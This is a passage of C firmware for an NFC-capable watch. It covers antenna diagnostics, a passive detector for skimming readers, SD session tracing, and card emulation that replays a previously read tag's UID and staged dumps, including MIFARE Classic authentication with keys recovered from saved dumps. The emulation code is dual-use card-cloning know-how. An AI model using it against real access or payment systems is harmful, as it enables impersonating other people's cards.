            vTaskDelay(pdMS_TO_TICKS(60));
            continue;
        }

        snap.amp_raw   = (uint8_t)((amp + 8) / 16);
        snap.phase_raw = (uint8_t)((ph  + 8) / 16);

        /* A re-zero request (re)starts the baseline accumulation (one settle cycle first). */
        if (s_probe_tare_req) {
            s_probe_tare_req = false;
            tare_skip = 1;
            tare_left = PROBE_TARE_CYCLES;
            tare_pp   = 0;
            s_pb_valid = false;
            s_probe_state = (int)NOCSIF_NFC_PROBE_TARING;
        }

        if (tare_left > 0 || !s_pb_valid) {
            if (tare_left > 0 && tare_skip > 0) {
                tare_skip--;
            } else if (tare_left > 0) {
                int n = PROBE_TARE_CYCLES - tare_left;
                tare_a[n] = amp;
                tare_p[n] = ph;
                if (pp > tare_pp) tare_pp = pp;
                if (--tare_left == 0) {
                    /* Mean = baseline; the largest cycle-to-cycle deviation = the noise floor the
                     * detection bar scales from (conservative: ~1.5-2 sigma over 8 cycles), never
                     * below the dithering / still-ADC minimum (see PROBE_QUANT_MIN_Q4). */
                    int32_t sa = 0, sp = 0;
                    for (int i = 0; i < PROBE_TARE_CYCLES; i++) { sa += tare_a[i]; sp += tare_p[i]; }
                    int32_t ma = (sa + PROBE_TARE_CYCLES / 2) / PROBE_TARE_CYCLES;
                    int32_t mp = (sp + PROBE_TARE_CYCLES / 2) / PROBE_TARE_CYCLES;
                    int32_t na = 0, np = 0;
                    for (int i = 0; i < PROBE_TARE_CYCLES; i++) {
                        int32_t ea = tare_a[i] - ma, ep = tare_p[i] - mp;
                        if (ea < 0) ea = -ea;
                        if (ep < 0) ep = -ep;
                        if (ea > na) na = ea;
                        if (ep > np) np = ep;
                    }
                    s_pb_amp_q8 = (sa * 16 + PROBE_TARE_CYCLES / 2) / PROBE_TARE_CYCLES;
                    s_pb_ph_q8  = (sp * 16 + PROBE_TARE_CYCLES / 2) / PROBE_TARE_CYCLES;
                    int32_t fmin = tare_pp >= 2 ? PROBE_NOISE_MIN_Q4 : PROBE_QUANT_MIN_Q4;
                    s_pb_na_q4  = (uint16_t)(na < fmin ? fmin : na);
                    s_pb_np_q4  = (uint16_t)(np < fmin ? fmin : np);
                    s_pb_pp     = tare_pp;
                    s_pb_valid  = true;
                    det.run = 0; det.det = false;
                    s_probe_state = (int)NOCSIF_NFC_PROBE_LIVE;
                }
            }
            /* Publish a neutral snapshot (zeroing, or waiting for a manual Re-zero) so the dial reads 0. */
            snap.baseline_valid = false;
            snap.amp_delta = snap.phase_delta = 0;
            snap.coupling  = 0;
            snap.loss_lean = 0;
            snap.confidence = 0;
            snap.snr_x10   = 0;
            snap.metal_class = NOCSIF_NFC_METAL_NONE;
            if (!s_pb_valid && tare_left == 0) { s_probe_state = (int)NOCSIF_NFC_PROBE_NEEDZERO; }
            probe_publish(&snap);
            vTaskDelay(pdMS_TO_TICKS(50));
            continue;
        }

        snap.baseline_valid = true;
        snap.amp_base   = (uint8_t)((s_pb_amp_q8 + 128) / 256);
        snap.phase_base = (uint8_t)((s_pb_ph_q8  + 128) / 256);
        snap.adc_pp     = s_pb_pp;
        probe_classify(&snap, amp, ph, &det);

        /* Auto-zero drift tracking: while nothing is detected and the reading sits under 1.5x the
         * floor (below the 2x bar), let the baseline creep after it (1/32 per cycle, q8 so small steps
         * don't truncate). Needed now that the bar is noise-relative — thermal drift of a fraction of
         * an LSB would otherwise false-trigger. Never runs while something is detected, so a held
         * object isn't zeroed away; a slow (several-second) creep-in can be partly absorbed — the usual
         * auto-tune trade-off. Off = the baseline stays put until a manual Re-zero. */
        snap.drift_track = s_probe_autozero && !det.det && snap.snr_x10 < PROBE_TRACK_X10;
        if (snap.drift_track) {
            s_pb_amp_q8 += (amp * 16 - s_pb_amp_q8) / PROBE_TRACK_DIV;
            s_pb_ph_q8  += (ph  * 16 - s_pb_ph_q8)  / PROBE_TRACK_DIV;
        }

        s_probe_state = (int)NOCSIF_NFC_PROBE_LIVE;
        probe_publish(&snap);
        vTaskDelay(pdMS_TO_TICKS(50));
    }

    if (s_reader) { s_reader->rfalFieldOff(); }   /* belt-and-braces: carrier down on exit */
    s_probe_state = (int)NOCSIF_NFC_PROBE_IDLE;
    publish_status("tap");
    publish_readout("Tap Read Tag to scan for a tag.");
}

/* ====================================================================================
 * TL12 — antenna field-power diagnostic (carrier + current-draw gauge).
 *
 * Reader/antenna-health facing: drives OUR carrier each cycle (the same field-pulse-under-SD-lock
 * pattern as probe_loop / the F3 metal probe) and reads Measure Amplitude + the RF driver rail
 * (VDD_RF) + the over-current (i_lim) bit, then derives a field-power gauge (amplitude) and a
 * current-draw / loading indication (the RF-rail droop under load, with the hard i_lim flag). The
 * chip has no true ammeter, so the current figure is the regulated-rail droop as a proxy — surfaced
 * honestly beside the raw mV + the over-current flag.
 * ==================================================================================== */

/* One field-power cycle. Caller holds the SD lock + has set NFC-A poller mode. */
static void antpwr_measure(nocsif_nfc_antpwr_t *a)
{
    RfalRfST25R3916Class *r = s_reader;

    /* RF-rail reference with the field OFF (the proxy baseline for current draw). */
    a->vdd_rf_idle_mv = r->st25r3916MeasureVoltage(ST25R3916_REG_REGULATOR_CONTROL_mpsv_vdd_rf);

    uint8_t txdrv = 0;
    r->st25r3916ReadRegister(ST25R3916_REG_TX_DRIVER, &txdrv);
    a->tx_drive = (uint8_t)(txdrv & ST25R3916_REG_TX_DRIVER_d_res_mask);

    ReturnCode fon = r->rfalFieldOnAndStartGT();     /* our carrier up (Initial RFCA guard) */
    a->field_up = (fon == ERR_NONE);

    uint32_t amp_sum = 0, ph_sum = 0;
    for (int i = 0; i < ANTPWR_SAMPLES; i++) {
        uint8_t amp = 0, ph = 0;
        r->st25r3916MeasureAmplitude(&amp);
        r->st25r3916MeasurePhase(&ph);
        amp_sum += amp; ph_sum += ph;
    }
    a->amp   = (uint8_t)((amp_sum + ANTPWR_SAMPLES / 2) / ANTPWR_SAMPLES);
    a->phase = (uint8_t)((ph_sum  + ANTPWR_SAMPLES / 2) / ANTPWR_SAMPLES);

    a->vdd_rf_mv = r->st25r3916MeasureVoltage(ST25R3916_REG_REGULATOR_CONTROL_mpsv_vdd_rf);
    uint8_t regres = 0;
    r->st25r3916ReadRegister(ST25R3916_REG_REGULATOR_RESULT, &regres);
    a->over_current = (regres & ST25R3916_REG_REGULATOR_RESULT_i_lim) != 0;

    r->rfalFieldOff();
}

/* Turn a measured cycle into the gauge + a plain-English verdict (ASCII only — the UI label font). */
static void antpwr_classify(nocsif_nfc_antpwr_t *a)
{
    int pwr = (int)a->amp * 100 / ANTPWR_AMP_FS;
    if (pwr > 100) pwr = 100;
    a->field_power = (uint8_t)pwr;

    int droop = (int)a->vdd_rf_idle_mv - (int)a->vdd_rf_mv;   /* rail sag under load = current-draw proxy */
    if (droop < 0) droop = 0;
    int load = droop * 100 / ANTPWR_LOAD_FS;
    if (load > 100) load = 100;
    a->load = (uint8_t)load;

    if (a->over_current) {
        snprintf(a->verdict, sizeof a->verdict, "Over-current: antenna may be shorted");
    } else if (!a->field_up) {
        snprintf(a->verdict, sizeof a->verdict, "Carrier did not start (no handshake)");
    } else if (a->field_power < ANTPWR_WEAK_PWR) {
        snprintf(a->verdict, sizeof a->verdict, "Weak field: coupling impaired");
    } else {
        snprintf(a->verdict, sizeof a->verdict, "Field radiating normally");
    }
    a->valid = true;
}

/* Continuous field-power loop (runs while s_antpwr_on, like probe_loop). Pulses the carrier under the
 * SD lock once per cycle; the field is dropped every cycle so SD isn't starved and the carrier can't be
 * left on if the screen goes away mid-cycle. */
static void antpwr_loop(void)
{
    if (!nocsif_sdcard_lock(1500)) {
        s_antpwr_state = (int)NOCSIF_NFC_ANTPWR_ERROR;
        s_antpwr_on = false;
        return;
    }
    if (!s_brought_up) { bring_up(); }
    nocsif_sdcard_unlock();
    if (!s_brought_up || s_reader == NULL || s_nfc == NULL) {
        s_antpwr_state = (int)NOCSIF_NFC_ANTPWR_ERROR;
        s_antpwr_on = false;
        return;
    }

    s_antpwr_state = (int)NOCSIF_NFC_ANTPWR_WARMUP;
    publish_status("field");
    publish_readout("Antenna field-power diagnostic\xE2\x80\xA6");

    nocsif_nfc_antpwr_t snap;
    memset(&snap, 0, sizeof snap);

    while (s_antpwr_on) {
        if (nocsif_sdcard_lock(1000)) {
            s_nfc->rfalNfcaPollerInitialize();   /* poller mode so field-on is valid */
            antpwr_measure(&snap);
            nocsif_sdcard_unlock();
        } else {
            vTaskDelay(pdMS_TO_TICKS(60));
            continue;
        }
        antpwr_classify(&snap);
        s_antpwr_state = (int)NOCSIF_NFC_ANTPWR_LIVE;
        antpwr_publish(&snap);
        vTaskDelay(pdMS_TO_TICKS(120));
    }

    if (s_reader) { s_reader->rfalFieldOff(); }   /* belt-and-braces: carrier down on exit */
    s_antpwr_state = (int)NOCSIF_NFC_ANTPWR_IDLE;
    publish_status("tap");
    publish_readout("Tap Read Tag to scan for a tag.");
}

/* ====================================================================================
 * TL8 — reader-field & relay awareness monitor (passive external-field sense).
 *
 * Keeps OUR carrier OFF and senses an EXTERNAL reader's field: the external-field-detector output
 * (rfalIsExtFieldOn, AUX efd_o) plus the RF amplitude the external carrier couples onto the antenna
 * (Measure Amplitude), against a quiescent baseline captured on entry. Nothing is radiated. A running
 * peak + rising-edge detection count gives relay / skimming awareness — when an unexpected reader
 * field appears.
 * ==================================================================================== */
static void rdrmon_loop(void)
{
    if (!nocsif_sdcard_lock(1500)) {
        s_rdrmon_state = (int)NOCSIF_NFC_RDRMON_ERROR;
        s_rdrmon_on = false;
        return;
    }
    if (!s_brought_up) { bring_up(); }
    nocsif_sdcard_unlock();
    if (!s_brought_up || s_reader == NULL || s_nfc == NULL) {
        s_rdrmon_state = (int)NOCSIF_NFC_RDRMON_ERROR;
        s_rdrmon_on = false;
        return;
    }

    s_rdrmon_state = (int)NOCSIF_NFC_RDRMON_WARMUP;
    publish_status("rdr");
    publish_readout("Hold the watch near a reader to sense its field\xE2\x80\xA6");

    nocsif_nfc_rdrmon_t snap;
    memset(&snap, 0, sizeof snap);

    int      base_left   = RDRMON_BASE_CYC;
    uint32_t base_sum    = 0;
    bool     was_present = false;

    while (s_rdrmon_on) {
        uint8_t amp = 0;
        bool    efd = false;
        if (nocsif_sdcard_lock(1000)) {
            s_nfc->rfalNfcaPollerInitialize();   /* configure the RX chain; the field stays OFF */
            s_reader->rfalFieldOff();            /* passive — never energize the antenna */
            uint32_t sum = 0;
            for (int i = 0; i < RDRMON_SAMPLES; i++) {
                uint8_t a = 0;
                s_reader->st25r3916MeasureAmplitude(&a);
                sum += a;
            }
            amp = (uint8_t)((sum + RDRMON_SAMPLES / 2) / RDRMON_SAMPLES);
            efd = s_reader->rfalIsExtFieldOn();
            nocsif_sdcard_unlock();
        } else {
            vTaskDelay(pdMS_TO_TICKS(RDRMON_CYCLE_MS));
            continue;
        }

        snap.amp_raw = amp;

        if (base_left > 0) {                     /* capture the quiescent baseline on entry */
            base_sum += amp;
            if (--base_left == 0) {
                snap.floor = (uint8_t)(base_sum / RDRMON_BASE_CYC);
                s_rdrmon_state = (int)NOCSIF_NFC_RDRMON_LIVE;
            }
            snap.strength = 0;
            snap.field_present = false;
            snprintf(snap.status, sizeof snap.status, "Zeroing baseline\xE2\x80\xA6 keep clear of readers");
            rdrmon_publish(&snap);
            vTaskDelay(pdMS_TO_TICKS(RDRMON_CYCLE_MS));
            continue;
        }

        int over = (int)amp - (int)snap.floor;
        if (over < 0) over = 0;
        int st = over * 100 / RDRMON_AMP_FS;
        if (st > 100) st = 100;
        snap.strength = (uint8_t)st;

        bool present = efd || (st >= RDRMON_ON_TH);
        snap.field_present = present;
        if (present && !was_present) { snap.detections++; }
        if (present) {
            snap.present_ms += RDRMON_CYCLE_MS;
            if (snap.strength > snap.peak) { snap.peak = snap.strength; }
        }
        was_present = present;

        if (present) {
            snprintf(snap.status, sizeof snap.status, "Reader field present \xC2\xB7 strength %u%%", snap.strength);
        } else {
            snprintf(snap.status, sizeof snap.status, "No reader field \xC2\xB7 peak %u%% \xC2\xB7 %u seen",
                     snap.peak, (unsigned)snap.detections);
        }
        s_rdrmon_state = (int)NOCSIF_NFC_RDRMON_LIVE;
        rdrmon_publish(&snap);
        vTaskDelay(pdMS_TO_TICKS(RDRMON_CYCLE_MS));
    }

    if (s_reader) { s_reader->rfalFieldOff(); }
    s_rdrmon_state = (int)NOCSIF_NFC_RDRMON_IDLE;
    publish_status("tap");
    publish_readout("Tap Read Tag to scan for a tag.");
}

/* ====================================================================================
 * TL13 — full contactless session trace capture -> SD (bounded).
 *
 * Arms NFC-A listen mode (the watch presents as a card — the chip answers REQA / anticollision /
 * SELECT in hardware) and logs the reader's command frames + the card-side responses it serves, to an
 * SD trace file. Single-antenna HF hardware can't passively sniff a third-party reader<->card link
 * (TL19); this traces a session in which the watch is the card. Bounded logging: opt-in, fresh file
 * per start, HARD byte cap, clearable.
 * ==================================================================================== */

/* A tiny built-in T2T image the trace answers READs from, so a cooperative reader keeps talking and
 * the trace shows a fuller session. pg3 = NDEF CC; pg4 = an empty NDEF TLV. */
static const uint8_t k_trace_t2t[64] = {
    0x04, 0x31, 0x4E, 0x88,   /* pg0: UID0-2 + BCC0 (illustrative)          */
    0x6F, 0x63, 0x53, 0x66,   /* pg1: UID3-6                                */
    0x00, 0x00, 0x00, 0x00,   /* pg2: internal + lock bytes                 */
    0xE1, 0x10, 0x06, 0x00,   /* pg3: CC — NDEF magic, v1.0, 48 B, R/W      */
    0x03, 0x00, 0xFE, 0x00,   /* pg4: empty NDEF message TLV + terminator   */
};

/* Append one frame line "<ts_us> <DIR> <len> <hex...>" to the open trace file. Caller holds the SD
 * lock + s_trace_f is open. Updates counters; sets the hard-cap flag (the bounded-logging rule). */
static void trace_log_line(int64_t ts, const char *dir, const uint8_t *data, uint16_t len)
{
    if (s_trace_f == NULL || s_trace.capped) { return; }
    char line[160];
    int n = snprintf(line, sizeof line, "%lld %s %u ", (long long)ts, dir, (unsigned)len);
    if (n < 0) { return; }
    size_t pos = (size_t)n;
    for (uint16_t i = 0; i < len && pos + 3u < sizeof line; i++) {
        pos += (size_t)snprintf(line + pos, sizeof line - pos, "%02X", data[i]);
    }
    if (pos + 1u < sizeof line) { line[pos++] = '\n'; }
    fwrite(line, 1, pos, s_trace_f);           /* stdio buffers; the SD write happens on fflush */
    s_trace.frames++;
    s_trace.bytes += (uint32_t)pos;
    if (s_trace.bytes >= s_trace.max_bytes) { s_trace.capped = true; }
}

/* Build the card-side reply to one reader frame (T2T READ / GET_VERSION from the built-in image).
 * Returns 1 with resp/rlen filled, or 0 to end the session. No hardware access. */
static int trace_build_response(const uint8_t *cmd, uint16_t clen, uint8_t *resp, uint8_t *rlen)
{
    *rlen = 0;
    if (clen == 0) { return 0; }
    uint8_t c = cmd[0];
    if (c == 0x50) { return 0; }                      /* HLTA — reader halts the card */
    if (c == 0x30 && clen >= 2) {                     /* T2T READ: 16 bytes (4 pages) from block cmd[1] */
        uint16_t off = (uint16_t)((uint16_t)cmd[1] * 4U);
        for (int i = 0; i < 16; i++) {
            uint16_t a = (uint16_t)(off + i);
            resp[i] = (a < sizeof k_trace_t2t) ? k_trace_t2t[a] : 0x00;
        }
        *rlen = 16;
        return 1;
    }
    if (c == 0x60) {                                  /* GET_VERSION — a plausible NTAG213 reply */
        static const uint8_t ver[8] = { 0x00, 0x04, 0x04, 0x02, 0x01, 0x00, 0x0F, 0x03 };
        memcpy(resp, ver, 8);
        *rlen = 8;
        return 1;
    }
    return 0;                                         /* unsupported command — end the session */
}

/* Serve + log one reader exchange: from the first application frame, log it (RDR>CARD), craft a reply,
 * log it (CARD>RDR) and transceive it, then handle each follow-up until the reader stops or the cap is
 * hit. Mirrors emu_serve_session; the frame logging is the TL13 addition. */
static void trace_serve_session(RfalRfST25R3916Class *r, const uint8_t *firstCmd, uint16_t firstBits)
{
    uint8_t  resp[32];
    uint8_t  rxNext[64];
    uint8_t  firstBuf[64];
    uint16_t n = (uint16_t)(firstBits / 8U);
    if (n > sizeof firstBuf) { n = sizeof firstBuf; }
    memcpy(firstBuf, firstCmd, n);

    const uint8_t *cmd  = firstBuf;
    uint16_t       clen = n;
    const uint32_t flags = (uint32_t)RFAL_TXRX_FLAGS_DEFAULT;   /* CRC + parity auto, AGC on */

    for (;;) {
        trace_log_line(esp_timer_get_time(), "RDR>CARD", cmd, clen);
        if (s_trace.capped) { break; }
        uint8_t rlen = 0;
        if (trace_build_response(cmd, clen, resp, &rlen) == 0 || rlen == 0) { break; }
        trace_log_line(esp_timer_get_time(), "CARD>RDR", resp, rlen);

        uint16_t rxBits = 0;
        ReturnCode rr = r->rfalTransceiveBlockingTxRx(resp, rlen, rxNext, (uint16_t)sizeof rxNext,
                                                      &rxBits, flags, rfalConvMsTo1fc(20));
        if (rr != ERR_NONE) { break; }          /* reader stopped / missed our reply */
        cmd  = rxNext;
        clen = (uint16_t)(rxBits / 8U);
    }
}

static void trace_loop(void)
{
    if (!nocsif_sdcard_lock(1500)) {
        s_trace_state = (int)NOCSIF_NFC_TRACE_ERROR;
        s_trace_on = false;
        return;
    }
    if (!s_brought_up) { bring_up(); }
    nocsif_sdcard_unlock();
    if (!s_brought_up || s_reader == NULL || s_nfc == NULL) {
        s_trace_state = (int)NOCSIF_NFC_TRACE_ERROR;
        s_trace_on = false;
        return;
    }

    /* Fresh counters + a fresh file (opt-in, truncate). Own /sd away from USB-MSC first. */
    memset(&s_trace, 0, sizeof s_trace);
    s_trace.max_bytes = NFC_TRACE_MAX;
    snprintf(s_trace.path, sizeof s_trace.path, "%s", NFC_TRACE_PATH);

    esp_err_t ce = nocsif_usb_gadget_claim_sd(2000);
    if (ce != ESP_OK) {
        s_trace_state = (int)NOCSIF_NFC_TRACE_ERROR;
        publish_readout(ce == ESP_ERR_INVALID_STATE ? "Trace needs the microSD (not File Share)."
                                                     : "Trace: microSD not ready.");
        s_trace_on = false;
        return;
    }
    if (!nocsif_sdcard_lock(3000)) {
        nocsif_usb_gadget_release_sd();
        s_trace_state = (int)NOCSIF_NFC_TRACE_ERROR;
        s_trace_on = false;
        return;
    }
    mkdir("/sd/nocsif", 0777);                 /* ignore EEXIST */
    mkdir(NFC_TRACE_DIR, 0777);
    s_trace_f = fopen(NFC_TRACE_PATH, "wb");
    if (s_trace_f != NULL) {
        int hn = fprintf(s_trace_f, "# NocSif NFC session trace (TL13) "
                                    "\xC2\xB7 fields: ts_us DIR len hex\n");
        if (hn > 0) { s_trace.bytes = (uint32_t)hn; }
        fflush(s_trace_f);
    }
    nocsif_sdcard_unlock();
    if (s_trace_f == NULL) {
        nocsif_usb_gadget_release_sd();
        s_trace_state = (int)NOCSIF_NFC_TRACE_ERROR;
        publish_readout("Trace: cannot write to the microSD.");
        s_trace_on = false;
        return;
    }

    RfalRfST25R3916Class *r = s_reader;

    /* Present the last NFC-A read's identity if we have one, else a benign default NFC-A UID. */
    rfalLmConfPA confA;
    memset(&confA, 0, sizeof confA);
    const nocsif_nfc_info_t *in = &s_info[s_info_i];
    uint8_t uid[10];
    uint8_t uidLen;
    uint8_t atqa0 = 0x44, atqa1 = 0x00, sak = 0x00;
    if (in->present && in->family == NOCSIF_NFC_FAM_A && in->uid_len >= 4) {
        uidLen = (in->uid_len > 10U) ? 10U : in->uid_len;
        memcpy(uid, in->uid, uidLen);
        if (in->has_atqa_sak) { atqa0 = in->atqa[0]; atqa1 = in->atqa[1]; sak = in->sak; }
    } else {
        static const uint8_t defuid[7] = { 0x04, 0x31, 0x4E, 0x6F, 0x63, 0x53, 0x66 };
        uidLen = 7;
        memcpy(uid, defuid, 7);
    }
    confA.nfcidLen = (uidLen >= 10) ? RFAL_LM_NFCID_LEN_10
                   : (uidLen >= 7)  ? RFAL_LM_NFCID_LEN_07
                                    : RFAL_LM_NFCID_LEN_04;
    memcpy(confA.nfcid, uid, uidLen);
    confA.SENS_RES[0] = atqa0;
    confA.SENS_RES[1] = atqa1;
    confA.SEL_RES     = sak;

    s_trace_state = (int)NOCSIF_NFC_TRACE_ARMED;
    publish_status("trace");
    publish_readout("Tracing \xC2\xB7 present a reader to the watch\xE2\x80\xA6");

    uint8_t  rxBuf[64];
    uint16_t rxLenBits = 0;
    uint32_t lastState = 0xFFFFFFFFU;
    bool     listenFailed = false;

    while (s_trace_on && !s_trace.capped) {
        if (!nocsif_sdcard_lock(1000)) { vTaskDelay(pdMS_TO_TICKS(60)); continue; }

        r->rfalFieldOff();   /* listen mode is passive — do not energize the field */
        nfc_listen_efd_auto(r);   /* field detector on, or listen never sees the reader */
        ReturnCode ls = r->rfalListenStart(RFAL_LM_MASK_NFCA, &confA, NULL, NULL,
                                           rxBuf, (uint16_t)(sizeof rxBuf * 8U), &rxLenBits);
        if (ls != ERR_NONE) {
            nocsif_sdcard_unlock();
            listenFailed = true;
            break;
        }
        r->rfalSetFDTListen(1172);   /* ~86 us ISO14443A PICC FDT grid for the application reply */

        uint32_t winStart = xTaskGetTickCount();
        bool     served   = false;
        while (s_trace_on && (int32_t)(xTaskGetTickCount() - winStart) < (int32_t)pdMS_TO_TICKS(600)) {
            r->rfalRunListenModeWorker();

            bool dataFlag = false;
            rfalLmState lst = r->rfalListenGetState(&dataFlag, NULL);
            if ((uint32_t)lst != lastState) {
                if (lst == RFAL_LM_STATE_ACTIVE_A || lst == RFAL_LM_STATE_ACTIVE_Ax) {
                    s_trace.sessions++;
                    s_trace_state = (int)NOCSIF_NFC_TRACE_ACTIVE;
                }
                lastState = (uint32_t)lst;
            }

            if (dataFlag) {
                trace_serve_session(r, rxBuf, rxLenBits);
                served = true;
                break;   /* exchange done — re-arm for the next reader tap */
            }
            vTaskDelay(pdMS_TO_TICKS(2));
        }

        r->rfalListenStop();
        if (s_trace_f) { fflush(s_trace_f); }   /* push this session's lines to SD under the lock */
        nocsif_sdcard_unlock();

        if (!served && s_trace_state == (int)NOCSIF_NFC_TRACE_ACTIVE) {
            s_trace_state = (int)NOCSIF_NFC_TRACE_ARMED;
        }
        if (!served) { vTaskDelay(pdMS_TO_TICKS(20)); }
    }

    /* Listen bypassed the high-level poller; drop the field + re-init so the next Read starts clean,
     * and close the trace file. */
    if (nocsif_sdcard_lock(1000)) {
        r->rfalFieldOff();
        s_nfc->rfalNfcInitialize();
        if (s_trace_f) { fflush(s_trace_f); fclose(s_trace_f); s_trace_f = NULL; }
        nocsif_sdcard_unlock();
    } else if (s_trace_f) {
        fclose(s_trace_f);   /* lock timeout — best-effort close */
        s_trace_f = NULL;
    }
    nocsif_usb_gadget_release_sd();

    s_trace_on = false;
    if (listenFailed) {
        s_trace_state = (int)NOCSIF_NFC_TRACE_ERROR;
        publish_status("err");
        publish_readout("Trace: listen-mode unavailable on this unit.");
    } else if (s_trace.capped) {
        s_trace_state = (int)NOCSIF_NFC_TRACE_CAPPED;
        publish_readout("Trace full (size cap) \xC2\xB7 clear to capture again.");
    } else {
        s_trace_state = (int)NOCSIF_NFC_TRACE_IDLE;
        publish_status("tap");
        publish_readout("Tap Read Tag to scan for a tag.");
    }
    ESP_LOGW(TAG, "  session trace stopped: frames=%u bytes=%u sessions=%d capped=%d",
             (unsigned)s_trace.frames, (unsigned)s_trace.bytes, s_trace.sessions, (int)s_trace.capped);
}

/* Delete the trace file + reset the counters (opt-in logging is clearable). Worker task only. */
static void do_trace_clear(void)
{
    s_trace_clear_req = false;
    if (nocsif_usb_gadget_claim_sd(2000) == ESP_OK) {
        if (nocsif_sdcard_lock(2000)) {
            remove(NFC_TRACE_PATH);
            nocsif_sdcard_unlock();
        }
        nocsif_usb_gadget_release_sd();
    }
    memset(&s_trace, 0, sizeof s_trace);
    s_trace.max_bytes = NFC_TRACE_MAX;
    s_trace_state = (int)NOCSIF_NFC_TRACE_IDLE;
    ESP_LOGI(TAG, "session trace cleared");
}

/* ====================================================================================
 * EM2/EM3/EM4/EM7/EM8 — card emulation (NFC-A listen mode).
 *
 * Serves a staged tag to a real reader. Built on the same rfalListenStart(RFAL_LM_MASK_NFCA,...)
 * path the reader-auth capture uses: the chip's PASSIVE_TARGET engine answers REQA/anticollision/
 * SELECT from the loaded UID/ATQA/SAK IN HARDWARE (EM2 — no firmware timing), and the listen worker
 * hands us the reader's first APPLICATION frame (ACTIVE_A). From there emu_serve_session crafts
 * replies (T2T READ, ISO-DEP ATS, ...) with rfalTransceiveBlockingTxRx, exactly as the capture
 * path's P2 reply does. See the honest polled-timing finding in nfc.h / docs/research/card-emulation.md.
 * ==================================================================================== */
/* W5-E2 — CRYPTO1 sector-key resolver for the Classic responder (RfalMf1Class::KeyResolver). Looks up
 * the 6-byte key for (sectorNo, authCmd): the staged per-record K2 key blob first (exact sector+slot,
 * then an any-sector key of the same slot), then the staged dump's sector trailer (a full saved dump
 * carries its recovered keys in the trailers). slot A = AUTH 0x60, slot B = 0x61. Returns false when no
 * key is known — the responder then ends the session instead of faking a handshake. No hardware access;
 * reads the module statics the worker owns while s_emu_on. */
static bool emu_resolve_key(void *user, uint8_t sectorNo, uint8_t authCmd, uint8_t outKey[6])
{
    (void)user;
    const uint8_t slot = (authCmd == RFAL_MF1_AUTH_KEY_B) ? NOCSIF_NFC_KEY_SLOT_B : NOCSIF_NFC_KEY_SLOT_A;

    if (s_emu_have_keys && s_emu_keys != NULL) {
        for (int pass = 0; pass < 2; pass++) {
            uint8_t n = s_emu_keys->count;
            if (n > NOCSIF_NFC_KEYS_MAX) { n = NOCSIF_NFC_KEYS_MAX; }
            for (uint8_t i = 0; i < n; i++) {
                if (s_emu_keys->ent[i].slot != slot) { continue; }
                const bool match = (pass == 0) ? (s_emu_keys->ent[i].sector == sectorNo)
                                               : (s_emu_keys->ent[i].sector == NOCSIF_NFC_KEY_SECTOR_ANY);
                if (match) { memcpy(outKey, s_emu_keys->ent[i].key, 6); return true; }
            }
        }
    }

    if (s_emu_img != NULL) {
        const int16_t fb  = RfalMf1Class::sectorFirstBlock(sectorNo);
        const uint8_t cnt = RfalMf1Class::sectorBlockCount(sectorNo);
        if (fb >= 0 && cnt > 0) {
            const uint32_t trailer = (uint32_t)(fb + cnt - 1) * RFAL_MF1_BLOCK_LEN;
            const uint32_t off = trailer + ((slot == NOCSIF_NFC_KEY_SLOT_B) ? 10U : 0U);
            if ((off + 6U) <= s_emu_img_len) { memcpy(outKey, &s_emu_img[off], 6); return true; }
        }
    }
    return false;
}

enum { EMU_END = 0, EMU_RESPOND };

/* Build the reply to one reader frame for the active mode. Returns EMU_RESPOND with resp/rlen filled
 * (to transmit), or EMU_END (no reply — the reader is done or sent an unsupported command, so the
 * session ends and listen re-arms). Updates the per-command counters (reads_served / auth_seen). The
 * image modes read from the staged PSRAM dump (s_emu_img, s_emu_img_len). No hardware access. */
static int emu_build_response(const uint8_t *cmd, uint16_t clen, uint8_t *resp, uint8_t *rlen)
{
    *rlen = 0;
    if (clen == 0) { return EMU_END; }
    uint8_t c = cmd[0];

    if (c == 0x50) { return EMU_END; }   /* HLTA (0x50 0x00) — reader halts the card; end the session */

    switch (s_emu_mode) {
    case NOCSIF_NFC_EMU_MODE_T2T:
        if (c == 0x30 && clen >= 2) {                 /* T2T READ: 16 bytes (4 pages) from block cmd[1] */
            uint16_t off = (uint16_t)((uint16_t)cmd[1] * 4U);
            for (int i = 0; i < 16; i++) {
                uint16_t a = (uint16_t)(off + i);
                resp[i] = (s_emu_img != NULL && a < s_emu_img_len) ? s_emu_img[a] : 0x00;
            }
            *rlen = 16;
            s_emu.reads_served++;
            return EMU_RESPOND;
        }
        if (c == 0x60) {                              /* GET_VERSION (NTAG / UL-EV1): 8 bytes if known */
            const nocsif_nfc_info_t *in = &s_info[s_info_i];
            if (in->version_len >= 8) {
                memcpy(resp, in->version, 8);
                *rlen = 8;
                s_emu.reads_served++;
                return EMU_RESPOND;
            }
            return EMU_END;                           /* unknown version -> let the reader fall back */
        }
        return EMU_END;                               /* unsupported T2T command */

    case NOCSIF_NFC_EMU_MODE_CLASSIC:
        /* CRYPTO1 AUTH is handled before this dispatcher by emu_serve_session (W5-E2 responder); any
         * other Classic frame reaching here is unsupported, so end the session. */
        if ((c == 0x60 || c == 0x61) && clen >= 2) { s_emu.auth_seen++; }
        return EMU_END;

    case NOCSIF_NFC_EMU_MODE_ISODEP:
        if (c == 0xE0) {                              /* RATS -> minimal ATS (EM7, static) */
            resp[0] = 0x01;                           /* TL = 1: shortest legal ATS (no T0/historical) */
            *rlen = 1;
            s_emu.reads_served++;
            return EMU_RESPOND;
        }
        if ((c & 0xE2) == 0x02) {                     /* ISO-DEP I-block APDU -> static "6D00" */
            resp[0] = (uint8_t)(c & 0x0B);            /* mirror the PCB block number / chaining bits */
            resp[1] = 0x6D; resp[2] = 0x00;           /* SW1 SW2: INS not supported (static emulation) */
            *rlen = 3;
            s_emu.reads_served++;
            return EMU_RESPOND;
        }
        return EMU_END;

    default:                                          /* EM2 UID-only: never answer an application frame */
        return EMU_END;
    }
}

/* Serve one reader exchange: starting from the first application frame (firstCmd/firstBits, delivered
 * by the listen worker at t_first), craft a reply and transceive it, then handle each follow-up frame
 * the reader sends — without re-arming — until the reader stops (ERR_TIMEOUT) or sends an unsupported
 * command. resp_latency_us records the firmware frame->reply turnaround (the finding); responded_in_time
 * is set when a reply is accepted and the reader sends another frame (the real "it worked here" signal). */
static void emu_serve_session(RfalRfST25R3916Class *r, const uint8_t *firstCmd,
                              uint16_t firstBits, int64_t t_first)
{
    uint8_t  resp[64];
    uint8_t  rxNext[64];
    uint8_t  firstBuf[64];
    uint16_t n = (uint16_t)(firstBits / 8U);
    if (n > sizeof firstBuf) { n = sizeof firstBuf; }
    memcpy(firstBuf, firstCmd, n);

    const uint8_t *cmd = firstBuf;
    uint16_t       clen = n;
    int64_t        t_cmd = t_first;
